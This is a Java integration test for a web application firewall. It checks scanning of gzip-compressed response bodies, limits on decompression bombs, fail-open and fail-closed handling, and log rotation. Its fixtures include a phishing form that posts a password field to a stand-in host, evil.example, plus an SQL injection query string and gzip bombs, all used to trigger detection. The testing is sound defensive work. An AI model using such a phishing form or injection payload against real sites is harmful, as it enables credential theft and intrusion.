package com.openweb.owc.tests;

import static org.assertj.core.api.Assertions.assertThat;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.util.zip.GZIPInputStream;
import java.util.zip.GZIPOutputStream;

import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.openweb.owc.bootstrap.OwcServer;
import com.openweb.owc.bootstrap.OwcServerBuilder;
import com.openweb.owc.core.lifecycle.LifecycleState;

/**
 * WAF 增强（本轮）：响应体 gzip 解压扫描 + waf.log 大小轮转 + 边界（非法 gzip / 解压炸弹 / failMode）。
 */
class WafEnhancementIntegrationTest {

    @TempDir
    Path tempDir;

    private OwcServer server;
    private HttpClient http;

    private static final String LEAK_HTML = "<html><head><title>Index of /secret</title></head><body>"
            + "<h1>Index of /secret</h1><a href=\"../\">Parent</a></body></html>";

    private static final String PHISH_HTML = "<html><body><form method=\"post\" action=\"https://evil.example/steal\">"
            + "<input name=\"pwd\"></form></body></html>";

    private static final String NORMAL_HTML = "<html><body><h1>Normal page</h1><p>hello</p></body></html>";

    public static class PlainServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/plain;charset=UTF-8");
            resp.getWriter().write("ok");
        }
    }

    public static class PlainLeakServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getWriter().write(LEAK_HTML);
        }
    }

    public static class GzipLeakServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            writeGzip(resp, "text/html;charset=UTF-8", LEAK_HTML.getBytes(StandardCharsets.UTF_8));
        }
    }

    public static class GzipPageServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            writeGzip(resp, "text/html;charset=UTF-8", NORMAL_HTML.getBytes(StandardCharsets.UTF_8));
        }
    }

    public static class GzipPhishServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            writeGzip(resp, "text/html;charset=UTF-8", PHISH_HTML.getBytes(StandardCharsets.UTF_8));
        }
    }

    /** Content-Encoding: gzip 但实际写的是明文（损坏/错配的响应）。 */
    public static class BrokenGzipServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.setHeader("Content-Encoding", "gzip");
            resp.getOutputStream().write("this is NOT gzip: <html>Index of /secret</html>"
                    .getBytes(StandardCharsets.UTF_8));
        }
    }

    /** gzip 解压后 = 目录列表 HTML + 1 MiB 填充（超过默认 64 KiB 扫描窗口；窗口内 payload 仍应被检出）。 */
    public static class GzipBombLeakServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            try (GZIPOutputStream gz = new GZIPOutputStream(bos)) {
                gz.write(LEAK_HTML.getBytes(StandardCharsets.UTF_8));
                gz.write("A".repeat(1024 * 1024).getBytes(StandardCharsets.US_ASCII));
            }
            writeGzipBytes(resp, "text/html;charset=UTF-8", bos.toByteArray());
        }
    }

    /** gzip 解压后 2 MiB 纯文本（压缩炸弹形态；不应 OOM / 不应长时间解压）。 */
    public static class GzipBombBenignServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] chunk = new byte[8192];
            java.util.Arrays.fill(chunk, (byte) 'B');
            try (GZIPOutputStream gz = new GZIPOutputStream(bos)) {
                for (int i = 0; i < 256; i++) {
                    gz.write(chunk);
                }
            }
            writeGzipBytes(resp, "text/html;charset=UTF-8", bos.toByteArray());
        }
    }

    /** 未支持的合法压缩编码（br）：WAF 不解压、跳过 body 扫描，但不得按 failMode=closed 误阻断。 */
    public static class UnsupportedEncodingServlet extends HttpServlet {
        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.setHeader("Content-Encoding", "br");
            resp.getOutputStream().write(LEAK_HTML.getBytes(StandardCharsets.UTF_8));
        }
    }

    private static void writeGzip(HttpServletResponse resp, String contentType, byte[] content) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try (GZIPOutputStream gz = new GZIPOutputStream(bos)) {
            gz.write(content);
        }
        writeGzipBytes(resp, contentType, bos.toByteArray());
    }

    private static void writeGzipBytes(HttpServletResponse resp, String contentType, byte[] gz) throws IOException {
        resp.setContentType(contentType);
        resp.setHeader("Content-Encoding", "gzip");
        resp.setContentLengthLong(gz.length);
        resp.getOutputStream().write(gz);
    }

    private static byte[] gunzip(byte[] gz) throws IOException {
        try (GZIPInputStream in = new GZIPInputStream(new ByteArrayInputStream(gz))) {
            return in.readAllBytes();
        }
    }

    @AfterEach
    void tearDown() throws Exception {
        if (server != null) {
            if (server.getState() == LifecycleState.STARTED) {
                server.stop();
            }
            if (server.getState() != LifecycleState.DESTROYED) {
                server.destroy();
            }
        }
    }

    private void start(String wafJson) throws Exception {
        Path conf = tempDir.resolve("conf");
        Files.createDirectories(conf);
        Path cfg = conf.resolve("server.json");
        Files.writeString(cfg, "{ \"waf\": " + wafJson + " }", StandardCharsets.UTF_8);
        server = OwcServerBuilder.create().baseDir(tempDir).configFile(cfg).port(0)
                .webapp(ctx -> {
                    ctx.addServlet("plain", PlainServlet.class).addMapping("/hello");
                    ctx.addServlet("plainLeak", PlainLeakServlet.class).addMapping("/plain-leak");
                    ctx.addServlet("gzLeak", GzipLeakServlet.class).addMapping("/gz-leak");
                    ctx.addServlet("gzPage", GzipPageServlet.class).addMapping("/gz-page");
                    ctx.addServlet("gzPhish", GzipPhishServlet.class).addMapping("/gz-phish");
                    ctx.addServlet("broken", BrokenGzipServlet.class).addMapping("/gz-broken");
                    ctx.addServlet("bombLeak", GzipBombLeakServlet.class).addMapping("/gz-bomb-leak");
                    ctx.addServlet("bombBenign", GzipBombBenignServlet.class).addMapping("/gz-bomb-benign");
                    ctx.addServlet("br", UnsupportedEncodingServlet.class).addMapping("/br-leak");
                })
                .start();
        http = HttpClient.newBuilder().version(HttpClient.Version.HTTP_1_1)
                .connectTimeout(Duration.ofSeconds(3)).build();
    }

    private HttpResponse<byte[]> getBytes(String path) throws Exception {
        HttpRequest req = HttpRequest.newBuilder(URI.create("http://127.0.0.1:" + server.port() + path))
                .timeout(Duration.ofSeconds(20)).header("Accept-Encoding", "gzip").GET().build();
        return http.send(req, HttpResponse.BodyHandlers.ofByteArray());
    }

    private static String text(HttpResponse<byte[]> r) {
        return new String(r.body(), StandardCharsets.UTF_8);
    }

    // ================================================================== 1) gzip 解压扫描

    @Test
    void gzipResponseCrsBodyRuleIsDetectedInDetectMode() throws Exception {
        start("""
                { "enabled": true, "mode": "detect", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": false } }
                """);
        HttpResponse<byte[]> r = getBytes("/gz-leak");
        assertThat(r.statusCode()).isEqualTo(200);
        assertThat(r.headers().firstValue("X-OWC-WAF")).contains("detected");
        // detect 模式响应体原样返回（仍是 gzip；WAF 不修改应用响应）。
        assertThat(r.headers().firstValue("Content-Encoding")).contains("gzip");
        assertThat(new String(gunzip(r.body()), StandardCharsets.UTF_8)).isEqualTo(LEAK_HTML);

        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("\"ruleId\":950130").contains("\"ruleFamily\":\"950\"")
                .contains("\"action\":\"detected\"").contains("RESPONSE_BODY");
        // 解压后的上下文不再带 Content-Encoding → CRS 950010「压缩体跳过」不会把 950 族全跳过
        assertThat(log).doesNotContain("\"ruleId\":950010");
    }

    @Test
    void gzipResponseCrsBodyRuleIsBlockedAndReplacesWithPlain403() throws Exception {
        start("""
                { "enabled": true, "mode": "block", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": false } }
                """);
        HttpResponse<byte[]> r = getBytes("/gz-leak");
        assertThat(r.statusCode()).isEqualTo(403);
        assertThat(r.headers().firstValue("X-OWC-WAF")).contains("blocked");
        // 403 拦截页是明文 HTML：不得残留 Content-Encoding: gzip（否则客户端按 gzip 解码拦截页失败）
        assertThat(r.headers().firstValue("Content-Encoding")).isEmpty();
        assertThat(text(r)).contains("Request blocked by OWC WAF").doesNotContain("Index of /secret");

        // 正常 gzip 页面不受影响（200 + 原样 gzip 字节）
        HttpResponse<byte[]> ok = getBytes("/gz-page");
        assertThat(ok.statusCode()).isEqualTo(200);
        assertThat(ok.headers().firstValue("X-OWC-WAF")).isEmpty();
        assertThat(ok.headers().firstValue("Content-Encoding")).contains("gzip");
        assertThat(new String(gunzip(ok.body()), StandardCharsets.UTF_8)).isEqualTo(NORMAL_HTML);

        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("\"ruleId\":950130").contains("\"action\":\"blocked\"");
    }

    @Test
    void gzipResponsePhishingDetectionWorksOnDecompressedHtml() throws Exception {
        start("""
                { "enabled": true, "mode": "block",
                  "response": { "enabled": true, "crs": true, "phishing": true } }
                """);
        HttpResponse<byte[]> r = getBytes("/gz-phish");
        assertThat(r.statusCode()).isEqualTo(403);
        assertThat(r.headers().firstValue("X-OWC-WAF")).contains("blocked");
        assertThat(r.headers().firstValue("Content-Encoding")).isEmpty();
        assertThat(text(r)).contains("Request blocked by OWC WAF");
        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("\"ruleFamily\":\"PHISHING\"").contains("991201");
        assertThat(getBytes("/gz-page").statusCode()).isEqualTo(200);
    }

    @Test
    void gzipResponseBelowThresholdIsOnlyLoggedAsDetected() throws Exception {
        // PL1 单条 950130 = ERROR 4 分 < 默认阈值 5：block 模式下也只记录（不得误拦）。
        start("""
                { "enabled": true, "mode": "block",
                  "response": { "enabled": true, "crs": true, "phishing": false } }
                """);
        HttpResponse<byte[]> r = getBytes("/gz-leak");
        assertThat(r.statusCode()).isEqualTo(200);
        assertThat(r.headers().firstValue("X-OWC-WAF")).contains("detected");
        assertThat(gunzip(r.body())).isEqualTo(LEAK_HTML.getBytes(StandardCharsets.UTF_8));
    }

    // ================================================================== 2) 非法 gzip / 不支持的编码 / 解压上限

    @Test
    void invalidGzipDoesNotCrashAndIsRecordedAsDecodeError() throws Exception {
        start("""
                { "enabled": true, "mode": "block", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": false } }
                """);
        // 默认 failMode=open：无法解码 → 跳过 body 扫描（不把 gzip 当明文乱扫、不崩溃），响应原样返回
        HttpResponse<byte[]> r = getBytes("/gz-broken");
        assertThat(r.statusCode()).isEqualTo(200);
        assertThat(r.headers().firstValue("X-OWC-WAF")).isEmpty();
        assertThat(text(r)).startsWith("this is NOT gzip:");
        // 服务仍正常；明文泄漏仍被拦（解压失败只影响该响应 body，不影响后续请求/其它规则）
        assertThat(getBytes("/hello").statusCode()).isEqualTo(200);
        assertThat(getBytes("/plain-leak").statusCode()).isEqualTo(403);

        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("\"ruleFamily\":\"RESPONSE-DECODE\"")
                .contains("\"action\":\"error\"").contains("invalid gzip");
        @SuppressWarnings("unchecked")
        java.util.Map<String, Object> stats = (java.util.Map<String, Object>) server.wafManager().status().get("stats");
        assertThat(((Number) stats.get("errors")).longValue()).isGreaterThanOrEqualTo(1);
    }

    @Test
    void invalidGzipWithFailModeClosedIsRejectedWithPlain403() throws Exception {
        start("""
                { "enabled": true, "mode": "block", "failMode": "closed", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": false } }
                """);
        HttpResponse<byte[]> r = getBytes("/gz-broken");
        assertThat(r.statusCode()).isEqualTo(403);
        assertThat(r.headers().firstValue("Content-Encoding")).isEmpty();
        assertThat(text(r)).contains("Request blocked by OWC WAF");
        // 正常 gzip 页面不受 failMode=closed 影响
        assertThat(getBytes("/gz-page").statusCode()).isEqualTo(200);
    }

    @Test
    void unsupportedContentEncodingIsSkippedExplicitlyWithoutFailClosed() throws Exception {
        start("""
                { "enabled": true, "mode": "block", "failMode": "closed", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": false } }
                """);
        // br 是合法编码（只是 WAF 不解压）：不得当作损坏响应按 failMode=closed 阻断；响应原样返回。
        HttpResponse<byte[]> r = getBytes("/br-leak");
        assertThat(r.statusCode()).isEqualTo(200);
        assertThat(r.headers().firstValue("Content-Encoding")).contains("br");
        assertThat(r.headers().firstValue("X-OWC-WAF")).isEmpty();
        assertThat(text(r)).contains("Index of /secret");
        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("\"ruleFamily\":\"RESPONSE-DECODE\"").contains("unsupported");
        // 正常 gzip 页面仍可解码（不受 br 影响）
        assertThat(getBytes("/gz-page").statusCode()).isEqualTo(200);
    }

    @Test
    void decompressionBombIsBoundedWhilePrefixIsStillScanned() throws Exception {
        start("""
                { "enabled": true, "mode": "detect", "anomalyThreshold": 4,
                  "response": { "enabled": true, "crs": true, "phishing": false } }
                """);
        // 解压后 >1 MiB（超过默认 64 KiB 窗口）：payload 在前 64 KiB 内 → 仍检出（超限不绕过窗口内检测）
        HttpResponse<byte[]> leak = getBytes("/gz-bomb-leak");
        assertThat(leak.statusCode()).isEqualTo(200);
        assertThat(leak.headers().firstValue("X-OWC-WAF")).contains("detected");
        String log = Files.readString(tempDir.resolve("logs/waf.log"), StandardCharsets.UTF_8);
        assertThat(log).contains("\"ruleId\":950130");

        // 2 MiB 解压炸弹（压缩后仅 ~2 KB）：必须快速返回、不 OOM、不误报
        long t0 = System.nanoTime();
        HttpResponse<byte[]> bomb = getBytes("/gz-bomb-benign");
        long ms = (System.nanoTime() - t0) / 1_000_000L;
        assertThat(bomb.statusCode()).isEqualTo(200);
        assertThat(bomb.headers().firstValue("X-OWC-WAF")).isEmpty();
        assertThat(ms).as("bounded decompression (%d ms)", ms).isLessThan(5000);
        assertThat(gunzip(bomb.body())).hasSize(2 * 1024 * 1024);
    }

    // ================================================================== 3) waf.log 按大小轮转

    @Test
    void wafLogRotatesBySizeAndContinuesWriting() throws Exception {
        start("""
                { "enabled": true, "mode": "detect",
                  "log": { "maxBytes": 1200, "keepFiles": 2 } }
                """);
        for (int i = 0; i < 10; i++) {
            HttpResponse<byte[]> r = getBytes("/hello?id=1%27%20OR%20%271%27%3D%271&n=" + i);
            assertThat(r.statusCode()).isEqualTo(200);
        }
        Path log = tempDir.resolve("logs/waf.log");
        Path b1 = tempDir.resolve("logs/waf.log.1");
        Path b2 = tempDir.resolve("logs/waf.log.2");
        assertThat(Files.exists(log)).isTrue();
        assertThat(Files.exists(b1)).as("超过 maxBytes 应轮转出 waf.log.1; log=%s; stats=%s",
                Files.exists(log) ? Files.readString(log) : "<missing>",
                server.wafManager().status().get("stats")).isTrue();
        assertThat(Files.exists(b2)).as("应保留第二份历史").isTrue();
        assertThat(Files.exists(tempDir.resolve("logs/waf.log.3"))).as("只保留 keepFiles=2 份历史").isFalse();
        assertThat(Files.size(log)).isLessThanOrEqualTo(1200L);
        assertThat(Files.size(b1)).isLessThanOrEqualTo(1200L);

        String current = Files.readString(log, StandardCharsets.UTF_8);
        String old = Files.readString(b1, StandardCharsets.UTF_8);
        assertThat(current).as("轮转后当前日志继续写").contains("\"action\":\"detected\"").contains("\"ruleId\":980002");
        assertThat(old).as("旧内容保留在轮转文件").contains("\"action\":\"detected\"");
        // 每行均为合法 JSON
        for (Path p : new Path[] {b2, b1, log}) {
            for (String line : Files.readAllLines(p, StandardCharsets.UTF_8)) {
                if (!line.isBlank()) {
                    assertThat(new com.fasterxml.jackson.databind.ObjectMapper().readTree(line).isObject()).isTrue();
                }
            }
        }

        @SuppressWarnings("unchecked")
        java.util.Map<String, Object> status = server.wafManager().status();
        @SuppressWarnings("unchecked")
        java.util.Map<String, Object> logStatus = (java.util.Map<String, Object>) status.get("log");
        assertThat(((Number) logStatus.get("maxBytes")).longValue()).isEqualTo(1200L);
        assertThat(((Number) logStatus.get("keepFiles")).intValue()).isEqualTo(2);
        assertThat(((Number) logStatus.get("rotations")).longValue()).isGreaterThanOrEqualTo(1);
        @SuppressWarnings("unchecked")
        java.util.Map<String, Object> configured = (java.util.Map<String, Object>) status.get("configured");
        assertThat(((Number) configured.get("logMaxBytes")).longValue()).isEqualTo(1200L);
        assertThat(((Number) configured.get("logKeepFiles")).intValue()).isEqualTo(2);
    }
}
